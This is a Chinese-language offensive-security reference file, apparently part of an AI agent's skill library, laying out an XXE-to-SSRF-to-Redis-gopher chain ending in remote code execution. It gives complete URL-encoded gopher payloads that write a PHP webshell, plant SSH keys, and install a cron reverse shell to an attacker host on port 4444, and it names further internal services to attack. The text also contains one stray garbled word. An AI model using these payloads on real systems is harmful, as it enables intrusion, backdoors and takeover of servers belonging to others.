# XXE → SSRF → Redis gopher → RCE 全链

本文件是 [xxe SKILL.md](../SKILL.md) 把基础 XXE 升级到 RCE 的最远路径。回指 [ssrf skill](../../ssrf-server-side-request-forgery/SKILL.md) 的 gopher 玩法。

## 链路总览

```
XXE 入手 (file 读 / SSRF)
  └─ ENTITY SYSTEM "http://127.0.0.1:6379/" 探内网 Redis
       └─ gopher:// 构造 Redis 协议帧
            └─ CONFIG SET dir / dbfilename + SET shell payload + SAVE → 写 webroot
                 └─ webshell → RCE
```

## 1. 用 XXE 探内网

```xml
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://127.0.0.1:6379/">]>
<foo>&xxe;</foo>
```
- Redis 6379 默认会响应 `-ERR wrong number of arguments` → 回显报错即 Redis 在
- 探其他服务：`:8080`(actuator)/`:9200`(ES)/`:2375`(Docker API)/`:11211`(Memcached) 见 SSRF skill `references/internal-service-exploitation.md`

## 2. gopher 构造 Redis 协议帧

Redis 协议 RESP：每行 `\r\n` 分隔，命令前 `*N`（参数数），每个参数前 `$len`。

### 写 webshell（CONFIG SET + SAVE）
resp 原始：
```
FLUSHALL\r\n
CONFIG SET dir /var/www/html\r\n
CONFIG SET dbfilename shell.php\r\n
SET x \n<?php system($_GET['c']);?>\n\r\n
SAVE\r\n
```

URL 编码后塞进 gopher URL（`%0d%0a` = `\r\n`，`%0a` = `\n`，`_` 后第一条数据）：
```xml
<!ENTITY xxe SYSTEM "gopher://127.0.0.1:6379/_FLUSHALL%0d%0aCONFIG%20SET%20dir%20/var/www/html%0d%0aCONFIG%20SET%20dbfilename%20shell.php%0d%0aSET%20x%20%0a%3C%3Fphp%20system(%24_GET%5B'c'%5D)%3B%3F%3E%0a%0d%0aSAVE%0d%0a">
```

XXE payload:
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "gopher://127.0.0.1:6379/_FLUSHALL%0d%0aCONFIG%20SET%20dir%20/var/www/html%0d%0aCONFIG%20SET%20dbfilename%20shell.php%0d%0aSET%20x%20%0a%3C%3Fphp%20system(%24_GET%5B'c'%5D)%3B%3F%3E%0a%0d%0aSAVE%0d%0a">]>
<foo>&xxe;</foo>
```

完成后 `http://目标/shell.php?c=id` 即 RCE。

## 3. 写 SSH 公钥（Linux 无 webroot 时）
```
CONFIG SET dir /root/.ssh
CONFIG SET dbfilename authorized_keys
SET x "\nssh-rsa AAAA...公钥...\n"
SAVE
```
gopher 同上编码。

## 4. 写 crontab（Linux 有 crontab 时）
```
CONFIG SET dir /var/spool/cron
CONFIG SET dbfilename root
SET x "\n*/1 * * * * bash -i >& /dev/tcp/attacker/4444 0>&1\n"
SAVE
```
1 分钟内 反弹 shell。

## 5. 注意

- **gopher 只在 Java Xerces / 某些 libxml 配置下生效** — Python/etc 通常 http only，打不成 gopher。
- **řetězecؐ 编码**：gopher URL 的 `_` 后所有字符要 URL 编码；`\r\n` 必须是 `%0d%0a`。
- **Redis 6.x 可能禁用 CONFIG（replication）** — 改用主从复制 RCE（rogue server），见 SSRF skill。
- **本链路成功即 Level 1 RCE**，按 `redis-webroot-rce` / `remote-cmd-execution` / `nps-operator` 收口正式控制面。
- gopher 构造易错（错一个字节 Redis 不认），工具 `Gopherus` 可自动生成各服务的 gopher payload：见 [../payloads-all-the-things/references/Server Side Request Forgery](../../payloads-all-the-things/references/Server%20Side%20Request%20Forgery/)。

## 6. 不止 Redis

gopher 还可打：
- **Memcached**（11211）：get/set 任意 key，可注入反序列化 gadget
- **SMTP**（25）：发邮件/SSRF
- **FastCGI**（9000）：执行 PHP 代码（`var/www/html/x.php`）
- **MySQL**（3306）：无密码认证绕过 / 查询
- **内网应用 API**：任何文本协议都可 gopher 注入
